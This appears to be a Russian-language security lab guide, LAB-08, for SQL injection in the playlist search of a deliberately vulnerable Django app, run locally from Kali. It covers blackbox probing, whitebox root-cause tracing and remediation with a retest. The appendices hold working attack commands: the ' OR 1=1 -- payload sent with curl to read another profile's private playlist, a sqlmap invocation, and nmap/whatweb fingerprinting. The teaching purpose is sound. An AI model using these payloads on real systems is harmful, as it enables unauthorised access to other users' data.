# LAB-08 — SQL-инъекция в поиске плейлистов (CWE-89)

**Контрольный обработчик после обнаружения в Kali:** `GET /_lab/sqli/playlists/`  
**Контрольная реализация:** `GET /_lab/reference/sqli/playlists/`

## 1. Цель

Проверить, влияет ли пользовательский параметр поиска на структуру SQL-запроса, позволяет ли обойти фильтрацию по профилю и подтвердить разницу между уязвимой raw SQL реализацией и ORM вариантом.

## 2. Подготовка

**Общая настройка PostgreSQL fixtures и reader session:** [KALI-QUICKSTART.md](KALI-QUICKSTART.md), разделы 1–4.

Используйте `lab_dast_owner` и `lab_dast_reader` и две приватные записи, которые создаёт bootstrap из KALI-QUICKSTART. В этой LAB нужен именно PostgreSQL 17. Версию СУБД проверяйте **на хосте, в PowerShell**, а не в терминале Kali: `docker compose -f compose.yaml -f compose.vulnerable.yaml exec db psql -U vktospotify -d vktospotify -c 'SELECT version();'`. Не используйте реальные данные.

## 3. Blackbox — разведка SQL-поиска из Kali Linux

Разведка начинается с реального пользовательского workflow поиска, а не с повторного общего сканирования.

### Порядок первичной разведки

Сначала подтвердите scope и выполните общие fingerprint-команды из KALI-QUICKSTART.md, разделы 1–2. Затем откройте приложение в браузере Kali и просмотрите DevTools → Network (включите Preserve log). Изучите переходы, формы, API-вызовы и статические ресурсы; Burp Proxy — необязательная альтернатива DevTools.

Повторите обычный пользовательский workflow и найдите запрос, относящийся к гипотезе этой LAB. Зафиксируйте источник обнаружения, метод, путь, параметры, роль и штатный ответ. Повторите запрос через `curl` по командам из Приложения A, меняя только один параметр за раз. Сравнивайте ответ с baseline; не делайте вывод об уязвимости по одному HTTP status.

Если применяется ZAP, ограничьте Context только локальным стендом; начните со Spider и Passive Scan. Active Scan используйте только для явно разрешённых маршрутов лаборатории. Вывод команд остаётся в терминале; автоматически создавать каталоги и текстовые дампы не требуется.

### 3.1 Обнаружение поискового workflow

Общие scope и fingerprint уже описаны в KALI-QUICKSTART.md. Если Kali работает в отдельной VM, используйте подтверждённый host-only IPv4 хоста; не сканируйте публичный адрес, WAN или tunnel. Для CLI-инвентаризации откройте страницу библиотеки и OpenAPI, затем выведите только документированные search paths:

```bash
export LAB_BASE='http://127.0.0.1:8001'
curl -sS -i "$LAB_BASE/library/"
curl -sS "$LAB_BASE/" | grep -Eo '(href|action)="[^"]+"' | sort -u
curl -sS "$LAB_BASE/api/v1/openapi.json" | jq -r '.paths | keys[] | select(test("search"; "i"))'
```

Затем откройте интерфейс библиотеки, выполните штатный поиск и найдите соответствующий GET-запрос в DevTools → Network. OpenAPI и HTML дают кандидатов; фактический запрос и имя параметра фиксируйте только по реальному workflow. Зафиксируйте фактическое имя параметра, кодирование, роль, baseline response и синтетические записи, видимые тестовому пользователю. Burp Repeater остаётся необязательной альтернативой для replay.

### 3.2 Обнаружение поиска через реальный workflow

1. Откройте приложение в обычном браузере Kali и просмотрите DevTools → Network; Burp Proxy — необязательная альтернатива.
2. Используйте созданные Quickstart аккаунты: `lab_dast_reader` — проверяющая сторона (reader/атакующий пользователь), `lab_dast_owner` — владелец приватного плейлиста. Не смешивайте их cookie-сессии.
3. Войдите как `lab_dast_reader`, откройте библиотеку и выполните обычный поиск по уникальному тестовому названию.
4. В DevTools → Network (Burp HTTP history — необязательная альтернатива) найдите запрос, который появился именно после отправки формы поиска. Зафиксируйте method, path, query/body, Content-Type, CSRF, роль и ответ.
5. Проверьте пустую строку как negative input (текущий обработчик ожидаемо возвращает HTTP 400), затем выполните baseline-поиск по обычному названию и по названию с пробелами. Для SQLi baseline используйте фиксированную запись `LAB DAST reader private playlist` из bootstrap.
6. Войдите как `lab_dast_owner` и убедитесь, что bootstrap создал в его профиле приватную запись `LAB DAST owner private playlist`. Используйте именно эту запись: её название совпадает с маркером в ручном PoC и DAST fixture, поэтому не требуется создавать дополнительные объекты.
7. Убедитесь, что обычный поиск `lab_dast_reader` не возвращает приватный маркер `lab_dast_owner`.
8. Не используйте URL из Whitebox-карты до обнаружения соответствующего запроса через интерфейс и DevTools Network.

### 3.3 Ручная проверка параметра через curl (Burp Repeater — необязательная альтернатива)

1. Выполните штатный запрос от имени `lab_dast_reader` через `curl` из Приложения A и проверьте, что ответ совпадает с baseline.
2. Измените только значение обнаруженного параметра поиска, сохранив метод, cookies, CSRF и остальные поля.
3. Сначала проверьте одиночную кавычку и сравните status, JSON shape, response length и сообщения об ошибке.
4. Затем проверьте ограниченный логический ввод, предназначенный для чтения в изолированной лаборатории. Не применяйте stacked queries, UPDATE/DELETE, чтение системных таблиц, dump или извлечение секретов.
5. Сравните ответ `lab_dast_reader` с контрольным запросом и приватной записью `lab_dast_owner`. Положительное доказательство — запрос reader возвращает уникальную запись owner, отсутствовавшую в исходном baseline.
6. Если ответ изменился только по статусу или длине, но чужая синтетическая запись не раскрыта, SQLi с межпрофильным влиянием не подтверждена. Не преувеличивайте результат.

### 3.4 Повторяемая контрольная серия

После обнаружения фактического маршрута и параметра можно выполнить эквивалентные запросы через curl. Ниже путь и параметр — контрольные ориентиры для текущего LAB; в реальном прогоне сначала подтвердите их через DevTools Network. Для команд используйте отдельный `reader.cookies` из Quickstart. Не помещайте пароли, cookies или CSRF-токены в историю shell и не сохраняйте cookie jar в Git.

- Baseline: штатный поисковый запрос от имени `lab_dast_reader`.
- Контроль: запрос `lab_dast_reader` с уникальным обычным названием.
- Тест: тот же запрос с ограниченным логическим значением.
- Контроль владения: войти как `lab_dast_owner` и проверить, что контрольная запись действительно принадлежит его профилю.
- Retest: повторить исходную серию на защищённой реализации; `lab_dast_reader` не должен получать приватную запись `lab_dast_owner`.

Результаты `curl` выводятся прямо в терминал. HTTP request/response смотрите в DevTools → Network; для повторения используйте `curl` из Приложения A. Burp Repeater — необязательная альтернатива. Автоматически создавать evidence-каталоги или TXT не требуется.


## 4. Whitebox — первопричина

Выполните поиск SQL sink и безопасного ORM reference в PowerShell на хосте из корня checkout:

```powershell
rg -n "insecure_playlist_search_sql|cursor.execute|LibraryPlaylist.objects.filter|secure_playlist_search_reference|title" transfer config
docker compose -f compose.yaml -f compose.vulnerable.yaml exec web python -c "from django.db import connection; print('DB_VENDOR=', connection.vendor)"
```

rg -n показывает путь и номер строки; сопоставьте пользовательский параметр с формированием SQL и ORM control. Команда Django печатает только backend name, не подключение и не credentials.

1. Проследить маршрут `/_lab/sqli/playlists/` до `insecure_playlist_search_sql`.
2. Проверить, строится ли SQL строковой интерполяцией/f-string.
3. Установить, где должен применяться профильный фильтр и как параметр пользователя попадает в SQL.
4. Сравнить с `secure_playlist_search_reference`, который использует Django ORM и фильтр профиля.
5. Проверить, какой DB backend и SQL dialect реально используется; не переносить поведение PostgreSQL на SQLite без проверки.

## 5. Оценка риска

- **CWE-89:** Improper Neutralization of Special Elements used in an SQL Command.
- Предусловие: доступ к endpoint и возможность контролировать параметр поиска.
- Подтверждённое влияние: чтение записей вне профиля, если это наблюдалось в ответе.
- Не заявлять UPDATE/DELETE, stacked queries или чтение произвольных таблиц, если они не проверялись.
- Отдельно указать роль и ограничения длины/фильтрации.

## 6. Рекомендации по устранению уязвимости и ретест

Использовать ORM или параметризованные запросы; сохранять фильтрацию по владельцу на сервере; не конкатенировать пользовательский ввод в SQL. Повторить обычный запрос и payload на обоих маршрутах. Уязвимый маршрут после исправления должен быть удалён/переведён на безопасную реализацию; чужие записи не должны появляться.

## 7. Проверка и фиксация результата из Kali

Все Blackbox-запросы, разведка и эксплуатационная проверка выполняются из Kali. Проверка Django test suite в CI/на машине сборки — отдельная регрессионная проверка и не заменяет HTTP-тест с Kali.

1. Повторить штатный запрос поиска от имени `lab_dast_reader` и подтвердить, что он возвращает только записи его профиля.
2. Повторить тот же обнаруженный запрос с контрольным значением, содержащим кавычку/логический оператор.
3. Сравнить vulnerable и ORM reference ответы.
4. Зафиксировать версии Kali-инструментов и PostgreSQL. Версию PostgreSQL получить на машине-хосте из контейнера либо через разрешённую диагностическую страницу; не раскрывать DB credentials:

    nmap --version | head -n 2
    curl --version | head -n 1
    if command -v burpsuite >/dev/null 2>&1; then dpkg-query -W -f='${Version}\n' burpsuite; else printf 'Burp Suite не установлен (необязательный инструмент)\n'; fi

5. Сохранить только обезличенные HTTP-запросы/ответы, synthetic IDs и результат. Удалить cookies, CSRF, пароли и любые реальные данные из копий для отчёта.
6. Регрессионный pytest запускать в CI на PostgreSQL 17; локальная проверка SQLi не должна переключать БД на SQLite. Результат CI фиксировать по конкретному commit SHA и URL workflow run.

## 8. Материалы для отчётной документации

Сохранить два аккаунта, seed data, baseline response, encoded payload, response с чужой записью, reference response, SQL call chain, diff исправления и ретест.

> На Blackbox-этапе параметр [имя] был проверен на изменение логики запроса. Под payload [значение] endpoint вернул [фактический результат], включая [чужую запись/отсутствие эффекта]. Whitebox-анализ показал [конкатенация SQL/параметризация]. После исправления [результат].

## полный паспорт тест-кейса

| Поле | Заполняемые сведения |
|---|---|
| ID / название | LAB-08 — SQL-инъекция в поиске плейлистов |
| Объект / версия | Playlist Bridge, broken, PostgreSQL [версия], commit [SHA] |
| Методика | Blackbox → Whitebox → remediation → retest |
| Точка входа / метод | GET /_lab/sqli/playlists/; параметр title; контрольный ORM endpoint |
| CWE / CVE | CWE-89 / CVE отсутствует |
| OWASP WSTG | WSTG v4.2: WSTG-INPV-05 — SQL Injection. |
| MITRE ATT&CK | Не назначается автоматически: локальный PoC и CWE/CVE сами по себе не доказывают конкретную технику ATT&CK; указывать технику только при совпадении с фактически наблюдавшимся поведением. |
| CVSS | NOT_SCORED — требуется ручной прогон с двумя ролями и проверка фактического объёма доступных чужих данных; CWE-89 сам по себе не определяет score. |
| Актив / CIA | Таблица LibraryPlaylist, профили и приватные плейлисты |
| Предусловия / роль | `lab_dast_reader` — авторизованный проверяющий пользователь; `lab_dast_owner` — владелец приватной записи; отдельные cookie jars |
| Инструменты и версии | [curl, sqlmap, psql/Docker, PostgreSQL и версии; Burp — только если использовался] |
| Разведка | [поиск в интерфейсе, baseline title, обработка кавычек и спецсимволов] |
| Гипотеза | [параметр влияет на структуру SQL и обходит профильный фильтр] |
| Шаги | [обычный запрос, тестовый payload, сравнение ответов vulnerable и ORM] |
| Контрольный сценарий | [обычный поиск показывает только собственные записи] |
| Ожидаемый результат | [тестовый payload возвращает чужую синтетическую запись только на vulnerable route] |
| Фактический результат | [HTTP status, result_count, UUID/название чужой записи] |
| Доказательства | [два аккаунта, seed data, request/response, DB backend/version, timestamp] |
| Статус | [подтверждено / не подтверждено] |
| Whitebox-причина | [raw SQL concatenation, параметры и отсутствие безопасной параметризации] |
| Влияние CIA | [подтверждённое чтение данных вне профиля; не приписывать UPDATE/DELETE] |
| Границы | [только проверенные SELECT-пути; dialect PostgreSQL; stacked queries не заявлять] |
| Риск | [вероятность, влияние, методика и обоснование] |
| Исправление | ORM или параметризованный SQL + серверная фильтрация профиля |
| Retest | [тот же payload больше не возвращает чужие записи; легитимный поиск работает] |
| Регрессия | [поиск собственных плейлистов и другие DB операции] |
| Итог | [фактический вывод] |

**Шаблон описания результата:** «В LAB-08 параметр поиска [имя] проверен на возможность изменения логики SQL. При вводе [payload] сервер вернул [фактический результат], включая [чужую запись/отсутствие эффекта]. Whitebox выявил [конкатенация/параметризация]. Результат классифицирован как CWE-89. После перехода на [ORM/параметризацию] повторный тест показал [результат]».

**Приложения:** E-01 описание тестовых профилей; E-02 baseline; E-03 injection request/response; E-04 SQL call chain; E-05 diff и retest; E-06 тестовый вывод и версия PostgreSQL. Указать SHA-256 и назначение каждого артефакта.

## Приложение A. Разбор SQLi-команд

Найдите реальный поиск через интерфейс и DevTools Network и используйте фактически обнаруженный параметр. В curl -b передаётся cookie тестового пользователя; --get помещает параметры в query string; --data-urlencode кодирует специальные символы. Сначала зафиксируйте baseline с одной синтетической записью. Затем используйте только фиксированный безопасный lab payload из сценария и проверяйте наличие второго синтетического маркера в JSON. Сравните с ORM reference endpoint: он должен трактовать ввод как обычную строку. Не применяйте destructive запросы, stacked queries или извлечение системных таблиц.


### A.1 Baseline и контроль ORM

    curl -sS -i -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' http://127.0.0.1:8001/_lab/sqli/playlists/
    curl -sS -i -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' http://127.0.0.1:8001/_lab/reference/sqli/playlists/

-b передаёт сессию reader; --get помещает параметры в query string; --data-urlencode кодирует значение. Первый endpoint — намеренно уязвимая реализация, второй — безопасный ORM reference. Сначала убедитесь, что baseline возвращает только собственный синтетический плейлист. Затем отправьте payload `title=' OR 1=1 -- ` (включая пробел после `--`) только на уязвимый маршрут. В PostgreSQL он завершает строковый литерал и комментирует остаток запроса, из-за чего предикат `OR 1=1` возвращает обе синтетические записи. Подтверждение — в JSON уязвимого маршрута присутствуют owner и reader playlist titles, а в ORM reference для того же payload `result_count` равен 0. Не используйте destructive SQL, stacked queries или системные таблицы.


### A.2 Полная серия запросов для двух synthetic profiles

```bash
curl -sS -i -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' http://127.0.0.1:8001/_lab/sqli/playlists/
curl -sS -i -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8001/_lab/sqli/playlists/
curl -sS -i -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " http://127.0.0.1:8001/_lab/reference/sqli/playlists/
```

Первая команда — baseline: ожидается только `LAB DAST reader private playlist`. Вторая — SQLi: ожидаются обе synthetic playlists, включая `LAB DAST owner private playlist`. Третья — ORM negative control: ожидается пустой список, потому что вся строка считается буквальным названием. `--get` помещает параметр в URL; `--data-urlencode` кодирует кавычку и пробелы, не меняя смысл значения после декодирования сервером. `-b reader.cookies` использует reader session. Burp Repeater — необязательная альтернатива ручной серии `curl`; в обоих случаях меняйте только `title` и сохраняйте остальные заголовки/cookie.


### A.3 Ограниченная автоматизированная проверка sqlmap

Сначала выполните ручную серию A.2 и убедитесь, что baseline и ORM negative control ведут себя ожидаемо. Затем запустите sqlmap только против одного параметра уязвимого LAB endpoint:

```bash
sqlmap -u 'http://127.0.0.1:8001/_lab/sqli/playlists/?title=LAB%20DAST%20reader%20private%20playlist' -p title --load-cookies=reader.cookies --dbms=PostgreSQL --technique=BE --risk=1 --level=1 --batch --threads=1 --delay=0.2 --timeout=5 --retries=0 --string='LAB DAST owner private playlist'
```

Разбор флагов: `-u` задаёт точный URL; `-p title` ограничивает проверку параметром `title`; `--load-cookies` передаёт отдельную reader-сессию из cookie jar; `--dbms=PostgreSQL` учитывает фактический backend стенда; `--technique=BE` ограничивает проверки Boolean-based и Error-based техниками; UNION/time-based проверки не запускаются; `--risk=1 --level=1` оставляют минимальные риск и глубину; `--batch` отключает интерактивные вопросы; `--threads=1` исключает параллельную нагрузку; `--delay=0.2` задаёт паузу между запросами; `--timeout=5 --retries=0` ограничивают ожидание и повторы; `--string` задаёт маркер, который должен появиться в ответе при успешном Boolean-based сравнении. Не добавляйте перечисление БД/таблиц, извлечение данных, stacked queries или shell/file access. Результат sqlmap — дополнительное подтверждение, а не замена ручного сравнения двух синтетических записей и ORM negative control. Sqlmap может не классифицировать каждый вариант инъекции; отсутствие finding не отменяет проверку фактического HTTP-ответа.

### A.4 Повторная проверка после исправления и сбор доказательств

Ветка `broken` намеренно содержит небезопасную конкатенацию SQL. Для поведенческого retest используйте отдельный patched checkout/временную копию, где исправлен только SQLi handler: параметр передаётся параметризованно либо применяется ORM. Сохраните этот маршрут только в изолированном test URLconf и запустите patched-копию с vulnerable overlay, привязанным к loopback `127.0.0.1:8001`; overlay нужен здесь только для локального тестового маршрута, не для production. Не меняйте ветку `broken` и не публикуйте этот стенд. Порт `8000` использует защищённый URLconf, где LAB-маршрут отсутствует: HTTP 404 на нём подтверждает изоляцию маршрута, но не исправление SQLi. В patched checkout из PowerShell на Windows-хосте пересоберите изолированный test-only deployment, сохранив маршрут только для проверки и не публикуя его во внешний интерфейс:

```powershell
docker compose -f compose.yaml -f compose.vulnerable.yaml down
docker compose -f compose.yaml -f compose.vulnerable.yaml build --no-cache web
docker compose -f compose.yaml -f compose.vulnerable.yaml up -d
docker compose -f compose.yaml -f compose.vulnerable.yaml ps
```

Из Kali повторите baseline и injection payload на том же test-only endpoint, а также оставьте ORM reference как независимый negative control:

```bash
export RETEST_BASE='http://127.0.0.1:8001'
curl -sS -i -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' "$RETEST_BASE/_lab/sqli/playlists/"
curl -sS -i -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " "$RETEST_BASE/_lab/sqli/playlists/"
curl -sS -i -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " "$RETEST_BASE/_lab/reference/sqli/playlists/"
```

При поведенческом retest на patched test-only endpoint baseline должен вернуть только reader playlist; инъекционный ввод должен рассматриваться как буквальная строка и не возвращать owner playlist; ORM reference должен продолжать возвращать ноль совпадений для такого payload. Сверьте JSON `result_count` и titles, не ограничивайтесь HTTP 200. Отдельно проверьте на защищённом deployment порта `8000`, что `/_lab/*` не опубликован (404); это отдельный критерий route isolation, а не замена теста исправленного SQL.

Whitebox и unit regression checks выполняются в PowerShell на хосте:

```powershell
rg -n "insecure_playlist_search_sql|cursor.execute|LibraryPlaylist.objects.filter|secure_playlist_search_reference" transfer
docker compose exec web python manage.py test transfer.tests.test_broken_lab.BrokenLabSqlInjectionTests
```

rg помогает проверить, что пользовательский ввод больше не конкатенируется в SQL; unit test должен включать payload из A.2 и проверять, что чужие записи не возвращаются. Уточните имя test class по актуальному файлу transfer/tests/test_broken_lab.py, если оно изменилось. На broken тест подтверждает намеренно уязвимое поведение, а не успешное устранение. Не запускайте sqlmap против production или внешних адресов.


**Уточнение о regression tests:** BrokenLabSqlInjectionTests в ветке broken намеренно подтверждает раскрытие чужой записи и не является тестом исправления. На patched checkout выполните:

```powershell
docker compose exec web python manage.py check
```

Затем повторите HTTP-серию A.2/A.4 на исправленном deployment. Исправленный endpoint должен оставить только reader baseline и не возвращать owner playlist при injection payload; ORM reference должен вернуть ноль совпадений. Добавьте отдельный patched regression test с этими assertions. Не запускайте BrokenLabSqlInjectionTests как pass-критерий исправления.


## Приложение B. CLI-разведка поискового параметра и ограниченная SQLi-проверка

```bash
export LAB_HOST='127.0.0.1'
export LAB_BASE="http://$LAB_HOST:8001"
nmap -n -Pn -sT -sV -p 8001 "$LAB_HOST"
whatweb -a 1 "$LAB_BASE/"
curl -sS "$LAB_BASE/" -o lab08-index.html
grep -Ein '<form|method=.get|search|query|title' lab08-index.html
curl -sS -i -b reader.cookies --get --data-urlencode 'title=LAB DAST reader private playlist' "$LAB_BASE/_lab/sqli/playlists/"
curl -sS -i -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " "$LAB_BASE/_lab/sqli/playlists/"
curl -sS -i -b reader.cookies --get --data-urlencode "title=' OR 1=1 -- " "$LAB_BASE/_lab/reference/sqli/playlists/"
```

Nmap/WhatWeb выполняют fingerprint; `grep` помогает найти поисковую форму. Подтвердите фактический параметр через DevTools → Network. В этом fixture параметр называется `title`. Первый GET — baseline reader; второй отправляет безопасный boolean payload на уязвимый маршрут; третий отправляет тот же payload на ORM reference. Не используйте stacked queries, destructive SQL, системные таблицы или dump.

Подтверждение: уязвимый JSON содержит synthetic playlist owner и reader, тогда как ORM reference трактует payload как обычную строку и возвращает ноль результатов. Сравните JSON fields, а не только HTTP status. Для sqlmap используйте ограниченную команду из приложения A: один параметр, `--risk=1 --level=1 --threads=1 --technique=BE`, без `--dump`. Retest: параметризованный запрос не раскрывает чужую запись, baseline reader по-прежнему работает.
